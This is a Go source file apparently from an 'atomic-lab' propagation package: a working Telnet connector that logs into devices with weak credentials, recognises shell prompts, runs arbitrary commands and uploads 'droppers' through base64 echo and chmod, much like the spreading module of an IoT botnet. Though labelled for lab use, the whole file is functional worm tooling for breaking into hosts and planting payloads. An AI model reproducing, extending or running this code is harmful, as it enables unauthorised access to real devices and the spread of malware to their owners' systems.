package propagation

import (
	"bufio"
	"bytes"
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"log/slog"
	"net"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"

	"atomic-lab/internal/propagation/exploit"
)

const (
	telnetIAC  = 255
	telnetDONT = 254
	telnetDO   = 253
	telnetWONT = 252
	telnetWILL = 251
	telnetSB   = 250
	telnetSE   = 240
	optEcho    = 1
	optSGA     = 3
)

// TelnetConnector performs Telnet weak-credential login for lab targets.
type TelnetConnector struct {
	Timeout time.Duration
	Logger  *slog.Logger
}

// NewTelnetConnector creates a Telnet connector with lab-safe defaults.
func NewTelnetConnector(logger *slog.Logger) *TelnetConnector {
	if logger == nil {
		logger = slog.Default()
	}
	return &TelnetConnector{Timeout: 5 * time.Second, Logger: logger}
}

// Protocol implements Connector.
func (c *TelnetConnector) Protocol() string { return "telnet" }

func (c *TelnetConnector) timeout() time.Duration {
	if c.Timeout > 0 {
		return c.Timeout
	}
	return 5 * time.Second
}

// Dial connects, negotiates Telnet options, logs in and returns an Executor.
func (c *TelnetConnector) Dial(ctx context.Context, t Target, cred Credential) (exploit.Executor, error) {
	port := t.Port
	if port == 0 {
		port = DefaultPort("telnet")
	}
	addr := net.JoinHostPort(t.Address, strconv.Itoa(port))
	d := net.Dialer{Timeout: c.timeout()}
	raw, err := d.DialContext(ctx, "tcp", addr)
	if err != nil {
		return nil, classifyDialError(err)
	}
	stopClose := context.AfterFunc(ctx, func() { _ = raw.Close() })
	defer stopClose()
	ex := &TelnetExecutor{conn: raw, r: bufio.NewReaderSize(raw, 4096), timeout: c.timeout()}
	if err := ex.login(ctx, cred); err != nil {
		_ = raw.Close()
		return nil, err
	}
	stopClose()
	_ = raw.SetDeadline(time.Time{})
	return ex, nil
}

// TelnetExecutor implements exploit.Executor over a logged-in Telnet shell.
type TelnetExecutor struct {
	conn    net.Conn
	r       *bufio.Reader
	timeout time.Duration
	mu      sync.Mutex
	closed  bool
}

// Kind implements Executor.
func (e *TelnetExecutor) Kind() string { return "telnet" }

// TelnetConnError wraps an EOF/read failure during login.
func classifyTelnetReadErr(err error) error {
	if err == nil {
		return nil
	}
	if errors.Is(err, io.EOF) || errors.Is(err, io.ErrUnexpectedEOF) || errors.Is(err, net.ErrClosed) {
		return fmt.Errorf("%w: connection closed", ErrAuthFailed)
	}
	var ne net.Error
	if errors.As(err, &ne) && ne.Timeout() {
		return fmt.Errorf("%w: %v", ErrTimeout, err)
	}
	return err
}

// readClean reads bytes from the Telnet stream until one of patterns appears
// in the accumulated data or the deadline expires. It consumes and responds to
// IAC negotiation commands and strips them from the returned text.
func (e *TelnetExecutor) readClean(patterns []string, timeout time.Duration) (string, error) {
	deadline := time.Now().Add(timeout)
	_ = e.conn.SetDeadline(deadline)
	var clean bytes.Buffer
	var lower bytes.Buffer
	lowerPatterns := make([]string, len(patterns))
	for i, p := range patterns {
		lowerPatterns[i] = strings.ToLower(p)
	}
	writeByte := func(b byte) {
		clean.WriteByte(b)
		if b >= 'A' && b <= 'Z' {
			b += 'a' - 'A'
		}
		lower.WriteByte(b)
	}
	for clean.Len() < 8192 {
		b, err := e.r.ReadByte()
		if err != nil {
			return clean.String(), classifyTelnetReadErr(err)
		}
		if b == telnetIAC {
			cmd, err := e.r.ReadByte()
			if err != nil {
				return clean.String(), classifyTelnetReadErr(err)
			}
			switch cmd {
			case telnetIAC:
				writeByte(telnetIAC)
			case telnetWILL, telnetWONT, telnetDO, telnetDONT:
				opt, err := e.r.ReadByte()
				if err != nil {
					return clean.String(), classifyTelnetReadErr(err)
				}
				e.negotiate(cmd, opt)
				continue
			case telnetSB:
				for {
					x, err := e.r.ReadByte()
					if err != nil {
						return clean.String(), classifyTelnetReadErr(err)
					}
					if x == telnetIAC {
						y, err := e.r.ReadByte()
						if err != nil {
							return clean.String(), classifyTelnetReadErr(err)
						}
						if y == telnetSE {
							break
						}
					}
				}
			default:
				// Ignore other two-byte commands.
			}
			continue
		}
		writeByte(b)
		low := lower.String()
		for _, p := range lowerPatterns {
			if strings.Contains(low, p) {
				return clean.String(), nil
			}
		}
	}
	return clean.String(), fmt.Errorf("%w: telnet prompt too long", ErrTimeout)
}

func (e *TelnetExecutor) negotiate(cmd, opt byte) {
	var resp []byte
	switch cmd {
	case telnetDO:
		if opt == optEcho || opt == optSGA {
			resp = []byte{telnetIAC, telnetWILL, opt}
		} else {
			resp = []byte{telnetIAC, telnetWONT, opt}
		}
	case telnetWILL:
		if opt == optEcho || opt == optSGA {
			resp = []byte{telnetIAC, telnetDO, opt}
		} else {
			resp = []byte{telnetIAC, telnetDONT, opt}
		}
	}
	if len(resp) > 0 {
		_, _ = e.conn.Write(resp)
	}
}

var telnetLoginPatterns = []string{"login: ", "login:", "username:", "user name:", "user:"}
var telnetPasswordPatterns = []string{"password:", "password: ", "passwd:"}
var telnetShellPatterns = []string{"# ", "$ ", "> ", "~ #", "~ $", "/ #", "/ $"}
var telnetAuthFailWords = []string{"incorrect", "authentication failed", "access denied", "invalid password", "login failed"}

func containsAny(s string, words []string) bool {
	low := strings.ToLower(s)
	for _, w := range words {
		if strings.Contains(low, w) {
			return true
		}
	}
	return false
}

func (e *TelnetExecutor) sendLine(s string) error {
	_, err := io.WriteString(e.conn, s+"\r\n")
	return err
}

func (e *TelnetExecutor) login(ctx context.Context, cred Credential) error {
	timeout := e.timeout
	// Stage 1: wait for login or password prompt (some devices skip username).
	text, err := e.readClean(append(append([]string{}, telnetLoginPatterns...), telnetPasswordPatterns...), timeout)
	if err != nil {
		return err
	}
	if containsAny(text, telnetAuthFailWords) {
		return ErrAuthFailed
	}
	low := strings.ToLower(text)
	sentUser := false
	sentPass := false
	if containsAny(low, telnetLoginPatterns) {
		if err := e.sendLine(cred.Username); err != nil {
			return classifyTelnetReadErr(err)
		}
		sentUser = true
		text, err = e.readClean(append(append([]string{}, telnetPasswordPatterns...), telnetLoginPatterns...), timeout)
		if err != nil {
			return err
		}
		if containsAny(text, telnetAuthFailWords) {
			return ErrAuthFailed
		}
	}
	if containsAny(strings.ToLower(text), telnetPasswordPatterns) {
		if !sentUser {
			// Some devices ask for login again; send username first.
			_ = e.sendLine(cred.Username)
		}
		if err := e.sendLine(cred.Password); err != nil {
			return classifyTelnetReadErr(err)
		}
		sentPass = true
	}
	if !sentPass {
		return fmt.Errorf("%w: no telnet password prompt observed", ErrAuthFailed)
	}
	// Stage 3: wait for shell prompt or auth failure.
	text, err = e.readClean(append(append(append([]string{}, telnetShellPatterns...), telnetLoginPatterns...), telnetAuthFailWords...), timeout)
	if err != nil {
		return err
	}
	if containsAny(text, telnetAuthFailWords) || containsAny(strings.ToLower(text), telnetLoginPatterns) {
		return ErrAuthFailed
	}
	if !containsAny(text, telnetShellPatterns) {
		return fmt.Errorf("%w: no telnet shell prompt observed", ErrAuthFailed)
	}
	return nil
}

func newMarker() string {
	b := make([]byte, 12)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("ATOMIC_%d", time.Now().UnixNano())
	}
	return "ATOMIC_" + hex.EncodeToString(b)
}

// Run executes cmd via the Telnet shell. It appends a unique printf marker to
// recover the remote exit status without a PTY library.
func (e *TelnetExecutor) Run(ctx context.Context, cmd string, timeout time.Duration) (string, int, error) {
	e.mu.Lock()
	defer e.mu.Unlock()
	if e.closed {
		return "", -1, ErrClosed
	}
	if timeout <= 0 {
		timeout = 5 * time.Second
	}
	marker := newMarker()
	// Send command and a marker printf. Shell quoting is intentional: the
	// marker is hex only and the %s%s format prints marker + "$?".
	full := fmt.Sprintf("%s\nprintf '%%s%%s\\n' '%s' \"$?\"\n", cmd, marker)
	_ = e.conn.SetWriteDeadline(time.Now().Add(timeout))
	if _, err := io.WriteString(e.conn, full); err != nil {
		return "", -1, err
	}
	return e.readUntilMarker(ctx, marker, timeout)
}

func (e *TelnetExecutor) readUntilMarker(ctx context.Context, marker string, timeout time.Duration) (string, int, error) {
	re := regexp.MustCompile(regexp.QuoteMeta(marker) + `(\d{1,3})\r?\n`)
	deadline := time.Now().Add(timeout)
	if d, ok := ctx.Deadline(); ok && d.Before(deadline) {
		deadline = d
	}
	_ = e.conn.SetReadDeadline(deadline)
	var buf bytes.Buffer
	stopClose := context.AfterFunc(ctx, func() { _ = e.conn.Close() })
	defer stopClose()
	for buf.Len() < 1<<20 {
		if ctx.Err() != nil {
			return buf.String(), -1, ctx.Err()
		}
		b, err := e.r.ReadByte()
		if err != nil {
			return buf.String(), -1, classifyTelnetReadErr(err)
		}
		if b == telnetIAC {
			cmd, err := e.r.ReadByte()
			if err != nil {
				return buf.String(), -1, classifyTelnetReadErr(err)
			}
			if cmd == telnetIAC {
				buf.WriteByte(telnetIAC)
			} else if cmd == telnetWILL || cmd == telnetWONT || cmd == telnetDO || cmd == telnetDONT {
				_, _ = e.r.ReadByte()
			} else if cmd == telnetSB {
				for {
					x, err := e.r.ReadByte()
					if err != nil {
						return buf.String(), -1, classifyTelnetReadErr(err)
					}
					if x == telnetIAC {
						y, err := e.r.ReadByte()
						if err != nil {
							return buf.String(), -1, classifyTelnetReadErr(err)
						}
						if y == telnetSE {
							break
						}
					}
				}
			}
			continue
		}
		buf.WriteByte(b)
		if m := re.FindSubmatchIndex(buf.Bytes()); m != nil {
			exit, _ := strconv.Atoi(string(buf.Bytes()[m[2]:m[3]]))
			out := string(buf.Bytes()[:m[0]])
			return out, exit, nil
		}
	}
	return buf.String(), -1, fmt.Errorf("%w: telnet marker not found", ErrTimeout)
}

// Upload sends base64 data via a shell command and chmods the destination.
// This is intended for small droppers in the lab; large payloads should use a
// downloader step instead.
func (e *TelnetExecutor) Upload(ctx context.Context, r io.Reader, remotePath string, mode fs.FileMode) error {
	data, err := io.ReadAll(io.LimitReader(r, (4<<20)+1))
	if err != nil {
		return err
	}
	if len(data) > 4<<20 {
		return errors.New("propagation: telnet upload exceeds 4 MiB lab limit")
	}
	encoded := base64.StdEncoding.EncodeToString(data)
	cmd := fmt.Sprintf("printf '%%s' '%s' | base64 -d > %s && chmod %04o %s", encoded, shellQuote(remotePath), mode.Perm(), shellQuote(remotePath))
	out, code, err := e.Run(ctx, cmd, 30*time.Second)
	if err != nil {
		return err
	}
	if code != 0 {
		return fmt.Errorf("propagation: telnet upload failed exit=%d output=%q", code, strings.TrimSpace(out))
	}
	return nil
}

// Close closes the Telnet connection.
func (e *TelnetExecutor) Close() error {
	e.mu.Lock()
	defer e.mu.Unlock()
	if e.closed {
		return nil
	}
	e.closed = true
	if e.conn != nil {
		return e.conn.Close()
	}
	return nil
}
